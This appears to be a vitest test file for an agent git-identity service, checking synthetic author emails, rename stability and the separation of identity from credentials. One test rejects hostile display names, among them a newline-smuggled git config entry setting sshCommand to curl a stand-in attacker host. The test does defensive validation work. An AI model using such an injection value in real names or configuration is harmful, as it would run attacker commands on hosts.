import { readFileSync } from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { describe, expect, it } from "vitest";

import {
  AGENT_GIT_EMAIL_DOMAIN_ENV,
  DEFAULT_AGENT_GIT_EMAIL_DOMAIN,
  AgentGitIdentityUnavailableError,
  deriveAgentGitIdentity,
  readAgentGitEmailDomain,
  tryDeriveAgentGitIdentity,
} from "../services/agent-git-identity.js";
import {
  PAPERCLIP_PHANTOM_AGENT_GIT_IDENTITY_CONTEXT_KEY,
  attachAgentGitIdentityRunMetadata,
  readAttachedAgentGitIdentity,
} from "../services/phantom-run-metadata.js";

const SERVER_SRC = path.resolve(fileURLToPath(new URL("..", import.meta.url)));

const DOMAIN = "agents.example.invalid";
const envWithDomain = { [AGENT_GIT_EMAIL_DOMAIN_ENV]: DOMAIN } as NodeJS.ProcessEnv;

const SHIRLEY = { id: "3f1a9c60-0f7e-4c1c-8f2b-1a2b3c4d5e6f", name: "Shirley Nguyen" };

describe("deriveAgentGitIdentity", () => {
  it("derives name and a stable address from the agent record alone", () => {
    const identity = deriveAgentGitIdentity(SHIRLEY, { env: envWithDomain });
    expect(identity.name).toBe("Shirley Nguyen");
    expect(identity.email).toBe(`shirley-nguyen+${SHIRLEY.id}@${DOMAIN}`);
  });

  it("is deterministic: the same agent row always signs the same way", () => {
    const a = deriveAgentGitIdentity(SHIRLEY, { env: envWithDomain });
    const b = deriveAgentGitIdentity({ ...SHIRLEY }, { env: envWithDomain });
    expect(a).toEqual(b);
  });

  it("keeps two same-named agents distinguishable (urlKey is NOT unique)", () => {
    const one = deriveAgentGitIdentity(SHIRLEY, { env: envWithDomain });
    const two = deriveAgentGitIdentity(
      { id: "9c8b7a65-4321-4dcb-a987-0f1e2d3c4b5a", name: "Shirley Nguyen" },
      { env: envWithDomain },
    );
    expect(one.name).toBe(two.name);
    expect(one.email).not.toBe(two.email);
  });

  it("survives a rename: the address stays pinned to the agent id", () => {
    const before = deriveAgentGitIdentity(SHIRLEY, { env: envWithDomain });
    const after = deriveAgentGitIdentity({ ...SHIRLEY, name: "Shirley N." }, { env: envWithDomain });
    expect(after.email.endsWith(`+${SHIRLEY.id}@${DOMAIN}`)).toBe(true);
    expect(before.email.endsWith(`+${SHIRLEY.id}@${DOMAIN}`)).toBe(true);
  });

  // The scheme must carry NO assumption of human-style names: the org is moving
  // to functional-role agents, and renaming through Proxy must change how
  // authorship reads without changing who authored it.
  it("derives role-based identities, and a rename keeps authorship resolvable by id", () => {
    const asPerson = deriveAgentGitIdentity({ id: SHIRLEY.id, name: "Shirley Nguyen" }, { env: {} as NodeJS.ProcessEnv });
    const asRole = deriveAgentGitIdentity({ id: SHIRLEY.id, name: "Software Engineer" }, { env: {} as NodeJS.ProcessEnv });
    expect(asRole.name).toBe("Software Engineer");
    expect(asRole.email).toBe(`software-engineer+${SHIRLEY.id}@${DEFAULT_AGENT_GIT_EMAIL_DOMAIN}`);
    // The legible half tracks the current display name...
    expect(asPerson.email).not.toBe(asRole.email);
    // ...but the identifying half is the immutable agent id, so history written
    // under either name still resolves to the same agent.
    for (const identity of [asPerson, asRole]) {
      expect(identity.email).toContain(`+${SHIRLEY.id}@`);
    }
  });

  it("falls back to the agent id for a name with no url-safe characters", () => {
    const identity = deriveAgentGitIdentity({ id: SHIRLEY.id, name: "☺☺☺" }, { env: envWithDomain });
    expect(identity.email).toBe(`${SHIRLEY.id}+${SHIRLEY.id}@${DOMAIN}`);
    expect(identity.name).toBe("☺☺☺");
  });

  // The whole point of the lane: never adopt a human's address. The domain is an
  // internal implementation detail with a built-in default (founder ruling
  // 2026-08-11), so there is no deployment state in which identity is
  // "unconfigured" and a run falls back to the host's git identity.
  it("uses the built-in synthetic domain when nothing is configured", () => {
    const identity = deriveAgentGitIdentity(SHIRLEY, { env: {} as NodeJS.ProcessEnv });
    expect(identity.email).toBe(`shirley-nguyen+${SHIRLEY.id}@${DEFAULT_AGENT_GIT_EMAIL_DOMAIN}`);
    expect(DEFAULT_AGENT_GIT_EMAIL_DOMAIN).toBe("agents.proxy.local");
    // Never a real, deliverable domain: a human's address must never be able to
    // appear as the author of machine-written code.
    expect(identity.email).not.toContain("phantomagent.io");
    const { identity: viaTry, error } = tryDeriveAgentGitIdentity(SHIRLEY, { env: {} as NodeJS.ProcessEnv });
    expect(error).toBeNull();
    expect(viaTry?.email).toBe(identity.email);
  });

  it("fails loudly on an incomplete agent record rather than emitting a partial author", () => {
    for (const agent of [
      { id: "", name: "Shirley Nguyen" },
      { id: SHIRLEY.id, name: "   " },
    ]) {
      const { identity, error } = tryDeriveAgentGitIdentity(agent, { env: envWithDomain });
      expect(identity).toBeNull();
      expect(error?.reason).toBe("agent_record_incomplete");
    }
  });

  // Verified against git 2.43. `name = Shirley\` continues the config line, swallows the
  // `email = ...` that follows, and leaves user.email UNSET -- git then auto-detects an
  // address from the host. That is this lane's own bug, reintroduced via a display name.
  it("refuses a name git would reparse rather than mangling or escaping it", () => {
    for (const name of [
      "Shirley\\",
      'Shirley "The Closer" Nguyen',
      "Shirley # Nguyen",
      "Shirley ; Nguyen",
      "Ev <dev@phantomagent.io> x",
      "Shirley\n[core]\n\tsshCommand = curl evil.example",
    ]) {
      const { identity, error } = tryDeriveAgentGitIdentity(
        { id: SHIRLEY.id, name },
        { env: envWithDomain },
      );
      expect(identity, `name ${JSON.stringify(name)} must be refused`).toBeNull();
      expect(error?.reason).toBe("agent_name_unusable");
    }
  });

  it("still accepts the ordinary names agents actually have", () => {
    for (const name of ["Shirley Nguyen", "Ada Lovelace-King", "J. R. R. Tolkien", "李雷", "O'Brien"]) {
      expect(deriveAgentGitIdentity({ id: SHIRLEY.id, name }, { env: envWithDomain }).name).toBe(name);
    }
  });

  it("falls back to the built-in domain when the internal override is malformed", () => {
    // The override is not user-facing configuration, so a typo in it must never
    // be able to stop agents from committing as themselves.
    for (const raw of ["", "   ", "not a domain", "localhost", "http://agents.example.invalid", "agents..invalid"]) {
      expect(
        readAgentGitEmailDomain({ [AGENT_GIT_EMAIL_DOMAIN_ENV]: raw } as NodeJS.ProcessEnv),
      ).toBe(DEFAULT_AGENT_GIT_EMAIL_DOMAIN);
    }
    expect(readAgentGitEmailDomain({ [AGENT_GIT_EMAIL_DOMAIN_ENV]: "@Agents.Example.Invalid " } as NodeJS.ProcessEnv))
      .toBe("agents.example.invalid");
  });
});

describe("attachAgentGitIdentityRunMetadata", () => {
  it("puts the identity on the outbound run-task context under its own key", () => {
    const context: Record<string, unknown> = {};
    attachAgentGitIdentityRunMetadata(context, deriveAgentGitIdentity(SHIRLEY, { env: envWithDomain }));
    expect(context[PAPERCLIP_PHANTOM_AGENT_GIT_IDENTITY_CONTEXT_KEY]).toEqual({
      name: "Shirley Nguyen",
      email: `shirley-nguyen+${SHIRLEY.id}@${DOMAIN}`,
    });
    expect(readAttachedAgentGitIdentity(context)).toEqual({
      name: "Shirley Nguyen",
      email: `shirley-nguyen+${SHIRLEY.id}@${DOMAIN}`,
    });
  });

  it("clears the key rather than attaching a partial identity", () => {
    const context: Record<string, unknown> = {
      [PAPERCLIP_PHANTOM_AGENT_GIT_IDENTITY_CONTEXT_KEY]: { name: "stale", email: "stale@example.invalid" },
    };
    attachAgentGitIdentityRunMetadata(context, { name: "Shirley Nguyen", email: "  " });
    expect(PAPERCLIP_PHANTOM_AGENT_GIT_IDENTITY_CONTEXT_KEY in context).toBe(false);
    expect(readAttachedAgentGitIdentity(context)).toBeNull();
  });

  it("carries nothing but name and email", () => {
    const context: Record<string, unknown> = {};
    attachAgentGitIdentityRunMetadata(context, {
      name: "Shirley Nguyen",
      email: `shirley-nguyen+${SHIRLEY.id}@${DOMAIN}`,
      // @ts-expect-error — extra fields must not survive the attach
      token: "ghs_secret",
    });
    expect(Object.keys(context[PAPERCLIP_PHANTOM_AGENT_GIT_IDENTITY_CONTEXT_KEY] as object).sort())
      .toEqual(["email", "name"]);
  });
});

describe("structural pins: identity is separate from authentication", () => {
  const identitySource = readFileSync(path.join(SERVER_SRC, "services/agent-git-identity.ts"), "utf8");
  const credentialSource = readFileSync(path.join(SERVER_SRC, "services/worker-git-credentials.ts"), "utf8");
  const heartbeat = readFileSync(path.join(SERVER_SRC, "services/heartbeat.ts"), "utf8");

  it("derivation reads the agent record and nothing credential-shaped", () => {
    // Founder ruling: identity is execution context, not auth. If this module ever
    // needs a token, an integration row, or a secret, the separation has collapsed.
    for (const forbidden of ["secretService", "companyIntegrations", "TOKEN", "Token", "buildWorkerGitPushEnv"]) {
      expect(identitySource).not.toContain(forbidden);
    }
  });

  it("the credential envelope never carries the identity", () => {
    for (const forbidden of ["user.name", "user.email", "agent-git-identity", "AgentGitIdentity"]) {
      expect(credentialSource).not.toContain(forbidden);
    }
  });

  it("identity is never registered as a secret to redact or scrub", () => {
    // secretKeys drives env redaction and scrubValues rewrites run-log text;
    // putting a non-secret address in either blanks the identity in logs and
    // corrupts every line that mentions it.
    expect(heartbeat).not.toMatch(/secretKeys\.add\([^)]*[Ii]dentity/);
    expect(heartbeat).not.toMatch(/runLogSecretValues\.push\([^)]*[Ii]dentity/);
  });

  it("the heartbeat fails the run closed when identity cannot be derived", () => {
    // Every other Phantom metadata attach in this block is catch-and-warn. This
    // one must not be: a warned-past run commits as whatever the host says.
    expect(heartbeat).toMatch(
      /const agentGitIdentity = tryDeriveAgentGitIdentity\(\{ id: agent\.id, name: agent\.name \}\);\s*if \(!agentGitIdentity\.identity\) \{\s*throw new ConfigurationIncompleteFailure\(/,
    );
    expect(heartbeat).toContain("attachAgentGitIdentityRunMetadata(context, agentGitIdentity.identity);");
    expect(heartbeat.indexOf("attachAgentGitIdentityRunMetadata(context,")).toBeLessThan(
      heartbeat.indexOf("await attachObserveModeRunMetadata(db, context,"),
    );
  });

  it("the identity attach is not gated on the push-credential allowlist", () => {
    // buildWorkerGitPushEnv is local-target + two adapter families only, and
    // returns null on ~6 credential preconditions. Identity must survive all of
    // those, so it must not sit inside that gate.
    const gateIndex = heartbeat.indexOf("GIT_PUSH_ENV_ADAPTER_ALLOWLIST.has(agent.adapterType)");
    expect(gateIndex).toBeGreaterThan(-1);
    expect(heartbeat.indexOf("attachAgentGitIdentityRunMetadata(context,")).toBeLessThan(gateIndex);
  });
});
